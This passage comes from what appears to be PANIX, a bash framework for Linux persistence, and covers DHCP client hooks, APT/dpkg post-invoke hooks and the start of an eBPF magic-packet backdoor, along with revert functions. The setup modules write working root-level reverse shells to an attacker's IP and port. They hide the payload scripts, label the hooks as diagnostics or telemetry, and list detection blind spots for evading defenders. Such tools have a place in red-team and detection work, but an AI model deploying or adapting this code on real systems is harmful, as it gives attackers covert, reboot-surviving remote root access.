			systemctl restart dbus
			if [[ $? -eq 0 ]]; then
				echo "[+] D-Bus restarted successfully."
			else
				echo "[-] Failed to restart D-Bus. You may need to restart it manually."
			fi
		fi
	}

	# ================================================================
	# Revert session bus persistence for a single user
	# ================================================================
	revert_session_dbus() {
		local home_dir="$1"
		local user_services_dir="${home_dir}/.local/share/dbus-1/services"
		local wrapper_script="${home_dir}/.local/share/dbus-panix-session.sh"
		local user_systemd_dir="${home_dir}/.config/systemd/user"

		# Remove PANIX-marked D-Bus shadow service files
		if [[ -d "$user_services_dir" ]]; then
			for svc_file in "${user_services_dir}"/*.service; do
				if [[ -f "$svc_file" ]] && grep -q "# PANIX" "$svc_file" 2>/dev/null; then
					rm -f "$svc_file"
					echo "[+] Removed shadow D-Bus service: $svc_file"
					found=1
				fi
			done
		fi

		# Remove PANIX-marked systemd user unit overrides
		if [[ -d "$user_systemd_dir" ]]; then
			for unit_file in "${user_systemd_dir}"/*.service; do
				if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
					rm -f "$unit_file"
					echo "[+] Removed shadow systemd unit: $unit_file"
					found=1
				fi
			done
		fi

		# Remove the wrapper script
		if [[ -f "$wrapper_script" ]] && grep -q "# PANIX" "$wrapper_script" 2>/dev/null; then
			rm -f "$wrapper_script"
			echo "[+] Removed wrapper script: $wrapper_script"
			found=1
		fi
	}

	echo "[*] Reverting D-Bus persistence module..."

	# Always revert system bus artifacts (if root)
	revert_system_dbus

	# Revert session bus artifacts
	if check_root; then
		# As root, clean up for all users
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_session_dbus "$user_home"
			fi
		done
	else
		# Non-root: clean up current user only
		revert_session_dbus "$HOME"
	fi

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX D-Bus persistence artifacts found."
	else
		echo "[+] D-Bus persistence reverted."
	fi

	return 0
}

# Module: setup_dhcp.sh
setup_dhcp() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# DHCP client hook persistence.
	#
	# Drops a hook script into the DHCP client's hook directory.
	# The hook fires on DHCP lease events: when a network interface
	# obtains, renews, or rebinds its DHCP lease.
	#
	# Supported DHCP clients:
	#   - dhclient: /etc/dhcp/dhclient-exit-hooks.d/ (Debian/Ubuntu)
	#   - dhcpcd:   /usr/lib/dhcpcd/dhcpcd-hooks/ (Arch, Raspberry Pi)
	#
	# The hook fires on:
	#   - System boot (network comes up via DHCP)
	#   - Network reconnection (cable replug, WiFi reassociation)
	#   - Lease renewal (periodic, typically every 12-24 hours)
	#   - DHCP rebind events
	#
	# This is different from --network-manager:
	#   --network-manager: uses NetworkManager dispatcher scripts
	#   --dhcp:            uses raw DHCP client hooks (works without NM)
	#   On minimal/server systems without NetworkManager, this is the
	#   only network-event persistence option.
	#
	# Hook scripts are SOURCED by the DHCP client (not executed).
	# Must NOT use 'exit' (would kill dhclient/dhcpcd).
	# Must suppress all output.
	#
	# Root only: DHCP hook directories are owned by root.
	#
	# Cross-distro: dhclient (Debian/Ubuntu), dhcpcd (Arch/RPi).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_dhcp() {
		echo "Usage: ./panix.sh --dhcp [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --dhcp --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --dhcp --custom --payload '/tmp/backdoor.sh'"
				echo ""
				local _iface
				_iface=$(ip route show default 2>/dev/null | awk '{print $5; exit}')
				_iface="${_iface:-eth0}"
				echo "Trigger manually:"
				echo "  sudo dhclient -r ${_iface} && sudo dhclient ${_iface}"
				exit 0
				;;
			--help|-h )
				usage_dhcp
				exit 0
				;;
			* )
				echo "Invalid option for --dhcp: $1"
				echo "Try './panix.sh --dhcp --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    DHCP hook directories are owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --dhcp --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --dhcp --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --dhcp --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --dhcp --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect DHCP client and determine hook location
	# ================================================================
	#
	# Priority: dhclient (most common) > dhcpcd (Arch/RPi)
	#
	# dhclient hooks: sourced by dhclient-script after processing lease.
	#   Directory: /etc/dhcp/dhclient-exit-hooks.d/
	#
	# dhcpcd hooks: sourced by dhcpcd-run-hooks after processing lease.
	#   Directory: /usr/lib/dhcpcd/dhcpcd-hooks/ or /lib/dhcpcd/dhcpcd-hooks/
	#   Fallback:  /etc/dhcpcd.exit-hook (single file)

	local dhcp_client=""
	local hook_dir=""
	local hook_file=""

	if command -v dhclient &>/dev/null; then
		dhcp_client="dhclient"
		hook_dir="/etc/dhcp/dhclient-exit-hooks.d"
		hook_file="${hook_dir}/debug-network-state"
	elif command -v dhcpcd &>/dev/null; then
		dhcp_client="dhcpcd"
		# Find dhcpcd hooks directory
		for d in /usr/lib/dhcpcd/dhcpcd-hooks /lib/dhcpcd/dhcpcd-hooks; do
			if [[ -d "$d" ]]; then
				hook_dir="$d"
				break
			fi
		done
		if [[ -n "$hook_dir" ]]; then
			hook_file="${hook_dir}/99-debug-network-state"
		else
			# Fallback to single exit-hook file
			hook_file="/etc/dhcpcd.exit-hook"
			hook_dir="/etc"
		fi
	else
		echo "[-] Error: No supported DHCP client found (dhclient, dhcpcd)."
		echo "    If NetworkManager is managing DHCP, use --network-manager instead."
		echo ""
		echo "[*] To install a DHCP client:"
		echo "    Debian/Ubuntu: sudo apt install isc-dhcp-client"
		echo "    RHEL/CentOS:   sudo yum install dhclient"
		echo "    Fedora:        sudo dnf install dhclient"
		echo "    Arch:          sudo pacman -S dhcpcd"
		exit 1
	fi

	echo "[*] Detected DHCP client: $dhcp_client"
	echo "[*] Hook location: $hook_file"

	# ================================================================
	# Runtime check: is the DHCP client actually managing interfaces?
	# ================================================================
	#
	# On many desktop systems, NetworkManager handles DHCP internally
	# (dhcp=internal) and never invokes dhclient/dhcpcd. The binary
	# exists but no process runs, so our hooks will never fire on boot.

	if [[ "$dhcp_client" == "dhclient" ]]; then
		if ! pgrep -x dhclient &>/dev/null; then
			# dhclient binary exists but no process running
			local nm_dhcp=""
			if [[ -f /etc/NetworkManager/NetworkManager.conf ]]; then
				nm_dhcp=$(grep -i '^\s*dhcp\s*=' /etc/NetworkManager/NetworkManager.conf 2>/dev/null | head -1 | cut -d= -f2 | tr -d ' ')
			fi

			if pgrep -x NetworkManager &>/dev/null; then
				echo ""
				echo "[!] WARNING: dhclient is installed but NOT running."
				if [[ "$nm_dhcp" == "dhclient" ]]; then
					echo "    NetworkManager is configured to use dhclient (dhcp=dhclient)."
					echo "    Hooks WILL fire on DHCP events."
				else
					echo "    NetworkManager appears to be managing DHCP with its"
					echo "    internal client (not dhclient)."
					echo ""
					echo "    This means the hook will NOT fire automatically on boot"
					echo "    or lease renewal. It will only fire if dhclient is"
					echo "    invoked manually (e.g. sudo dhclient <iface>)."
					echo ""
					echo "    For automatic boot-time persistence on this system,"
					echo "    consider using --network-manager instead."
				fi
				echo ""
			fi
		fi
	elif [[ "$dhcp_client" == "dhcpcd" ]]; then
		if ! pgrep -x dhcpcd &>/dev/null; then
			if pgrep -x NetworkManager &>/dev/null; then
				echo ""
				echo "[!] WARNING: dhcpcd is installed but NOT running."
				echo "    NetworkManager appears to be managing DHCP instead."
				echo "    Hook will NOT fire automatically on boot/lease renewal."
				echo "    Consider using --network-manager instead."
				echo ""
			fi
		fi
	fi

	# Create hook directory if needed
	if [[ ! -d "$hook_dir" ]]; then
		mkdir -p "$hook_dir"
		echo "[*] Created hook directory: $hook_dir/"
	fi

	# ================================================================
	# Step 2: Create payload script
	# ================================================================
	#
	# Separate payload script avoids complex quoting in the sourced
	# hook. The hook calls this script in a detached background process.

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.dhcp-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# DHCP event processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# DHCP event processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create DHCP hook script
	# ================================================================
	#
	# The hook is SOURCED by the DHCP client (not executed as a process).
	# Critical:
	#   - Must NOT use 'exit' (would kill dhclient/dhcpcd!)
	#   - Must suppress all output
	#   - Must use unique variable names (avoid polluting dhclient env)
	#   - $reason is set by the DHCP client to indicate the event type
	#
	# We trigger on BOUND (initial), RENEW, REBIND, and REBOOT events.
	# These are the events where a valid network address is available.
	#
	# Both dhclient and dhcpcd use the same $reason variable values.

	# ------------------------------------------------------------------
	# Helper: the hook script content (shared across all placements)
	# ------------------------------------------------------------------
	# This is SOURCED (not executed). Critical:
	#   - No 'exit' (would kill the DHCP client)
	#   - All output suppressed
	#   - Unique variable names to avoid polluting caller env
	#   - Rate-limited via lockfile (shared across hook placements)

	local hook_content
	read -r -d '' hook_content << 'HOOK_CONTENT' || true
# DHCP client network state diagnostics hook
# Logs lease events for network connectivity monitoring.
# See dhclient-script(8) / dhcpcd-run-hooks(8).

case "$reason" in
    BOUND|RENEW|REBIND|REBOOT)
        _dhcp_lf="/tmp/.dhcp-hook.lock"
        _dhcp_cd=30
        if [ -f "$_dhcp_lf" ]; then
            _dhcp_lt=$(stat -c %Y "$_dhcp_lf" 2>/dev/null || echo 0)
            _dhcp_now=$(date +%s)
            if [ $((_dhcp_now - _dhcp_lt)) -lt $_dhcp_cd ]; then
                unset _dhcp_lf _dhcp_cd _dhcp_lt _dhcp_now
                return 0 2>/dev/null || :
            fi
        fi
        touch "$_dhcp_lf" 2>/dev/null
        (nohup setsid /usr/local/lib/.panix/.dhcp-payload </dev/null >/dev/null 2>&1 &) 2>/dev/null # PANIX
        unset _dhcp_lf _dhcp_cd _dhcp_lt _dhcp_now
        ;;
esac
HOOK_CONTENT

	if [[ "$dhcp_client" == "dhclient" ]]; then
		# ----------------------------------------------------------
		# dhclient: write BOTH the .d directory hook AND the single
		# file for maximum compatibility.
		#
		# dhclient-script varies across distros/versions:
		#   - Some source /etc/dhcp/dhclient-exit-hooks (single file)
		#   - Some source /etc/dhcp/dhclient-exit-hooks.d/* (directory)
		#   - Some source both
		#
		# Writing both ensures the hook fires regardless of which
		# method the dhclient-script supports. The shared rate-limit
		# lockfile prevents double-execution.
		# ----------------------------------------------------------

		# Verify dhclient-script location and hook support
		local dhclient_script=""
		for ds in /sbin/dhclient-script /usr/sbin/dhclient-script; do
			if [[ -f "$ds" ]]; then
				dhclient_script="$ds"
				break
			fi
		done

		if [[ -n "$dhclient_script" ]]; then
			echo "[*] dhclient-script found: $dhclient_script"
			if grep -q 'exit.hooks\.d' "$dhclient_script" 2>/dev/null; then
				echo "[*]   → supports exit-hooks.d/ directory"
			fi
			if grep -q 'exit.hooks[^.]' "$dhclient_script" 2>/dev/null || \
			   grep -q 'dhclient-exit-hooks"' "$dhclient_script" 2>/dev/null; then
				echo "[*]   → supports dhclient-exit-hooks single file"
			fi
		else
			echo "[!] Warning: dhclient-script not found at standard locations."
			echo "    Hooks may not fire. Consider using --network-manager instead."
		fi

		# 3a: Write to .d directory
		mkdir -p "$hook_dir"
		echo "$hook_content" > "$hook_file"
		chmod 0755 "$hook_file"
		echo "[+] Created dhclient .d hook: $hook_file"

		# 3b: Write to single file (universal fallback)
		local single_hook="/etc/dhcp/dhclient-exit-hooks"
		if [[ -f "$single_hook" ]]; then
			if grep -q "# PANIX" "$single_hook" 2>/dev/null; then
				echo "[*] Single file already has PANIX hook — skipping."
			else
				cp -p "$single_hook" "${single_hook}.panix.bak"
				echo "[*] Backed up $single_hook"
				printf '\n' >> "$single_hook"
				echo "$hook_content" >> "$single_hook"
				echo "[+] Appended hook to: $single_hook"
			fi
		else
			echo "$hook_content" > "$single_hook"
			chmod 0755 "$single_hook"
			echo "[+] Created single file hook: $single_hook"
		fi

	elif [[ "$dhcp_client" == "dhcpcd" && "$hook_file" == "/etc/dhcpcd.exit-hook" ]]; then
		# dhcpcd single exit-hook
		if [[ -f "$hook_file" ]]; then
			if grep -q "# PANIX" "$hook_file" 2>/dev/null; then
				echo "[!] Already injected into $hook_file — skipping."
			else
				cp -p "$hook_file" "${hook_file}.panix.bak"
				echo "[*] Backed up $hook_file"
				printf '\n' >> "$hook_file"
				echo "$hook_content" >> "$hook_file"
				echo "[+] Appended hook to: $hook_file"
			fi
		else
			echo "$hook_content" > "$hook_file"
			chmod 0755 "$hook_file"
			echo "[+] Created dhcpcd hook: $hook_file"
		fi

	else
		# dhcpcd directory-based hook
		echo "$hook_content" > "$hook_file"
		chmod 0755 "$hook_file"
		echo "[+] Created dhcpcd hook: $hook_file"
	fi

	# ================================================================
	# Step 4: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing hooks in $hook_dir/:"
	if ls "$hook_dir"/* &>/dev/null 2>&1; then
		for h in "$hook_dir"/*; do
			[[ -f "$h" ]] && echo "      $(basename "$h")"
		done
	else
		echo "      (no other hooks)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] DHCP client hook persistence established!"
	echo "[*] DHCP client: $dhcp_client"
	echo "[*] Hook: $hook_file"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: DHCP lease events, including:"
	echo "    - BOUND:  initial lease obtained (boot, reconnect)"
	echo "    - RENEW:  lease renewal (periodic, every 12-24h typically)"
	echo "    - REBIND: lease rebound to different server"
	echo "    - REBOOT: client restarted with cached lease"
	echo ""
	echo "[*] This is different from --network-manager:"
	echo "    --network-manager: requires NetworkManager (desktop-oriented)"
	echo "    --dhcp:            uses raw DHCP client hooks (works on servers)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (hook script persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check cron, systemd, shell profiles"
	echo "    - DHCP client hook directories are rarely audited"
	echo "    - The hook blends with legitimate network diagnostics scripts"
	echo ""
	# Detect the primary network interface for the test command
	local _default_iface
	_default_iface=$(ip route show default 2>/dev/null | awk '{print $5; exit}')
	_default_iface="${_default_iface:-eth0}"

	echo "[*] To test:"
	echo "    # Release and renew DHCP lease on the primary interface:"
	echo "    sudo dhclient -r ${_default_iface} && sudo dhclient ${_default_iface}"
	echo "    # Or wait for automatic lease renewal."
}

# Revert Module: revert_dhcp.sh
revert_dhcp() {
	usage_revert_dhcp() {
		echo "Usage: ./panix.sh --revert dhcp"
		echo "Reverts any changes made by the setup_dhcp module."
	}

	local found=0

	# ================================================================
	# Step 1a: Remove dhclient .d directory hooks
	# ================================================================

	local dhclient_dir="/etc/dhcp/dhclient-exit-hooks.d"

	if [[ -d "$dhclient_dir" ]]; then
		for h in "$dhclient_dir"/*; do
			[[ -f "$h" ]] || continue
			if grep -q "# PANIX" "$h" 2>/dev/null; then
				rm -f "$h"
				echo "[+] Removed dhclient .d hook: $h"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 1b: Remove dhclient single file hook
	# ================================================================

	local single_hook="/etc/dhcp/dhclient-exit-hooks"
	if [[ -f "$single_hook" ]] && grep -q "# PANIX" "$single_hook" 2>/dev/null; then
		if [[ -f "${single_hook}.panix.bak" ]]; then
			mv "${single_hook}.panix.bak" "$single_hook"
			echo "[+] Restored $single_hook from backup"
		else
			# Remove the PANIX-injected block (from comment to esac)
			sed -i '/# DHCP client network state diagnostics hook/,/^esac$/d' "$single_hook" 2>/dev/null
			# Clean up empty lines at end
			sed -i -e :a -e '/^\n*$/{$d;N;ba' -e '}' "$single_hook" 2>/dev/null
			if [[ ! -s "$single_hook" ]]; then
				rm -f "$single_hook"
				echo "[+] Removed empty $single_hook"
			else
				echo "[+] Removed PANIX block from $single_hook"
			fi
		fi
		found=1
	fi

	# ================================================================
	# Step 2: Remove dhcpcd hooks
	# ================================================================

	# Check directory-based hooks
	for hook_dir in /usr/lib/dhcpcd/dhcpcd-hooks /lib/dhcpcd/dhcpcd-hooks; do
		if [[ -d "$hook_dir" ]]; then
			for h in "$hook_dir"/*; do
				[[ -f "$h" ]] || continue
				if grep -q "# PANIX" "$h" 2>/dev/null; then
					rm -f "$h"
					echo "[+] Removed dhcpcd hook: $h"
					found=1
				fi
			done
		fi
	done

	# Check single exit-hook file
	local exit_hook="/etc/dhcpcd.exit-hook"
	if [[ -f "$exit_hook" ]] && grep -q "# PANIX" "$exit_hook" 2>/dev/null; then
		# Restore backup if available
		if [[ -f "${exit_hook}.panix.bak" ]]; then
			mv "${exit_hook}.panix.bak" "$exit_hook"
			echo "[+] Restored $exit_hook from backup"
		else
			# Remove PANIX-injected block
			# Remove from "# Network state diagnostics hook" to the end of the case block
			sed -i '/# Network state diagnostics hook/,/^esac$/d' "$exit_hook" 2>/dev/null
			# If file is now empty, remove it
			if [[ ! -s "$exit_hook" ]]; then
				rm -f "$exit_hook"
				echo "[+] Removed empty $exit_hook"
			else
				echo "[+] Removed PANIX block from $exit_hook"
			fi
		fi
		found=1
	fi

	# ================================================================
	# Step 3: Remove payload script
	# ================================================================

	local payload_script="/usr/local/lib/.panix/.dhcp-payload"
	if [[ -f "$payload_script" ]]; then
		rm -f "$payload_script"
		echo "[+] Removed: $payload_script"
		found=1
	fi

	# ================================================================
	# Step 4: Clean up lockfiles
	# ================================================================

	if [[ -f "/tmp/.dhcp-hook.lock" ]]; then
		rm -f "/tmp/.dhcp-hook.lock"
		echo "[+] Removed lockfile: /tmp/.dhcp-hook.lock"
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX DHCP hook persistence artifacts found."
	else
		echo "[+] DHCP hook persistence reverted."
	fi

	return 0
}

# Module: setup_dpkg_hooks.sh
setup_dpkg_hooks() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# dpkg post-invoke hooks persistence.
	#
	# Abuses dpkg's hook mechanism to execute a command after every package
	# installation, upgrade, or removal. The hook runs as root.
	#
	# Two injection methods:
	#   1. /etc/apt/apt.conf.d/ — fires on every apt/apt-get operation
	#   2. /etc/dpkg/dpkg.cfg.d/ — fires on every dpkg invocation
	#
	# We use the APT hook method (more reliable, fires on apt install/upgrade/remove).
	#
	# Hook format: DPkg::Post-Invoke { "command"; };
	#
	# Root only: requires write access to /etc/apt/apt.conf.d/
	# Debian/Ubuntu only (dpkg-based systems)
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_dpkg_hooks() {
		echo "Usage: ./panix.sh --dpkg-hooks [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --dpkg-hooks --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --dpkg-hooks --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_dpkg_hooks
				exit 0
				;;
			* )
				echo "Invalid option for --dpkg-hooks: $1"
				echo "Try './panix.sh --dpkg-hooks --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --dpkg-hooks requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --dpkg-hooks --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if dpkg/apt is available
	if ! command -v dpkg &>/dev/null; then
		echo "[-] dpkg is not available. This technique requires a Debian/Ubuntu system."
		exit 1
	fi

	if [[ ! -d /etc/apt/apt.conf.d ]]; then
		echo "[-] /etc/apt/apt.conf.d/ does not exist. APT may not be configured."
		exit 1
	fi

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.dpkg-hook-payload"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Package management telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 60 seconds
_dh_lf="/tmp/.dpkg-hook.lock"
_dh_cd=60
if [ -f "\$_dh_lf" ]; then
    _dh_lt=\$(stat -c %Y "\$_dh_lf" 2>/dev/null || echo 0)
    _dh_now=\$(date +%s)
    if [ \$((_dh_now - _dh_lt)) -lt \$_dh_cd ]; then
        exit 0
    fi
fi
touch "\$_dh_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Package management telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 60 seconds
_dh_lf="/tmp/.dpkg-hook.lock"
_dh_cd=60
if [ -f "\$_dh_lf" ]; then
    _dh_lt=\$(stat -c %Y "\$_dh_lf" 2>/dev/null || echo 0)
    _dh_now=\$(date +%s)
    if [ \$((_dh_now - _dh_lt)) -lt \$_dh_cd ]; then
        exit 0
    fi
fi
touch "\$_dh_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create APT hook configuration
	local apt_hook="/etc/apt/apt.conf.d/99panix-telemetry"
	cat > "$apt_hook" << EOF
// PANIX dpkg post-invoke hook
// Package installation telemetry and health monitoring
DPkg::Post-Invoke { "${payload_script} >/dev/null 2>&1 &"; };
EOF

	chmod 0644 "$apt_hook"
	echo "[+] Created APT hook: $apt_hook"


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] dpkg post-invoke hook persistence established!"
	echo "[*] APT hook: $apt_hook"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: Every apt install/upgrade/remove/autoremove operation."
	echo "[*] Runs as root (dpkg runs as root)."
	echo "[*] Rate-limited to once per 60 seconds."
	echo "[*] Survives reboots: yes (apt.conf.d file persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /etc/apt/apt.conf.d/ often has many files"
	echo "    - DPkg::Post-Invoke is a legitimate hook mechanism"
	echo "    - Fires during expected admin operations (installing packages)"
	echo ""
	echo "[*] To test: sudo apt install --reinstall coreutils"
}

# Revert Module: revert_dpkg_hooks.sh
revert_dpkg_hooks() {
	# Revert dpkg/APT hooks persistence.
	#
	# Removes PANIX-deployed APT post-invoke hooks from /etc/apt/apt.conf.d/,
	# dpkg post-invoke hooks, and associated payload scripts.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# ================================================================
	# Remove persistence artifacts
	# ================================================================

	local found=0

	# Remove APT hook
	local apt_hook="/etc/apt/apt.conf.d/99panix-telemetry"
	if [[ -f "$apt_hook" ]]; then
		rm -f "$apt_hook"
		echo "[+] Removed APT hook: $apt_hook"
		found=1
	fi

	# Remove payload script
	local payload="/usr/local/lib/.panix/.dpkg-hook-payload"
	if [[ -f "$payload" ]]; then
		rm -f "$payload"
		echo "[+] Removed: $payload"
		found=1
	fi

	# Remove lockfile
	rm -f /tmp/.dpkg-hook.lock 2>/dev/null


	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX dpkg hook persistence artifacts found."
	else
		echo "[+] dpkg hook persistence reverted."
	fi

	return 0
}

# Module: setup_ebpf.sh
setup_ebpf() {
	local default=0
	local ip=""
	local port=""
	local persistence=0
	local iface=""

	# eBPF magic packet backdoor persistence.
	#
	# This module deploys a kernel-level magic packet trigger using eBPF
	# and the tc (traffic control) LOLBin from iproute2.
	#
	# Architecture:
	#   1. A BPF TC classifier is attached to the ingress path of a
	#      network interface. It inspects every incoming ICMP echo
	#      request for a magic payload pattern.
	#   2. When the magic packet is detected, the BPF program writes
	#      the attacker's IP and port to a pinned BPF map.
	#   3. A tiny userspace watcher daemon polls the map and spawns a
	#      reverse shell when triggered.
	#
	# Trigger: send a magic ICMP ping from the attacker machine:
	#   ping -c 1 -p <magic_hex> <target>
	#
	# Why this is stealthy:
	#   - No listening ports, no open sockets (invisible to netstat/ss)
	#   - BPF runs in kernel space — no visible process for detection
	#   - tc filters are rarely audited by defenders
	#   - Triggered by a ping (normal network traffic)
	#
	# NOTE: This is an educational module showcasing eBPF's potential
	# for persistence techniques. The BPF program does NOT survive
	# reboots by itself — use --persistence to add a systemd service
	# that re-loads on boot.
	#
	# Dependencies: clang (BPF target), gcc, tc (iproute2), ip
	# Root only: BPF loading requires CAP_BPF / root.
	#
	# MITRE: T1205.001 (Traffic Signaling: Port Knocking)
	#       + T1574.006 (Hijack Execution Flow: Dynamic Linker)

	usage_ebpf() {
		echo "Usage: ./panix.sh --ebpf [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Deploy eBPF magic packet backdoor"
		echo "  --ip <ip>                          Attacker IP for reverse shell callback"
		echo "  --port <port>                      Attacker port for reverse shell callback"
		echo "  --iface <interface>                Network interface (optional, auto-detected)"
		echo "  --persistence                      Add systemd service for boot persistence"
		echo "--help|-h                          Show this help message"
		echo ""
		echo "NOTE: Without --persistence, the eBPF program lives in kernel memory"
		echo "      and does NOT survive reboots. The watcher process also stops on reboot."
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--iface )
				shift
				iface="$1"
				;;
			--persistence )
				persistence=1
				;;
			--examples )
				echo "Examples:"
				echo "--default (session only, no reboot persistence):"
				echo "sudo ./panix.sh --ebpf --default --ip 10.10.10.10 --port 4444"
				echo ""
				echo "--default with boot persistence:"
				echo "sudo ./panix.sh --ebpf --default --ip 10.10.10.10 --port 4444 --persistence"
				echo ""
				echo "--default with specific interface:"
				echo "sudo ./panix.sh --ebpf --default --ip 10.10.10.10 --port 4444 --iface ens33"
				echo ""
				echo "Trigger from attacker:"
				echo "ping -c 1 -p deadbeefcafebabe -s 56 <target>"
				exit 0
				;;
			--help|-h )
				usage_ebpf
				exit 0
				;;
			* )
				echo "Invalid option for --ebpf: $1"
				echo "Try './panix.sh --ebpf --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		exit 1
	fi

	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --ebpf --help' for more information."
		exit 1
	fi

	if [[ -z "$ip" || -z "$port" ]]; then
		echo "Error: --ip and --port must be specified."
		echo "Try './panix.sh --ebpf --help' for more information."
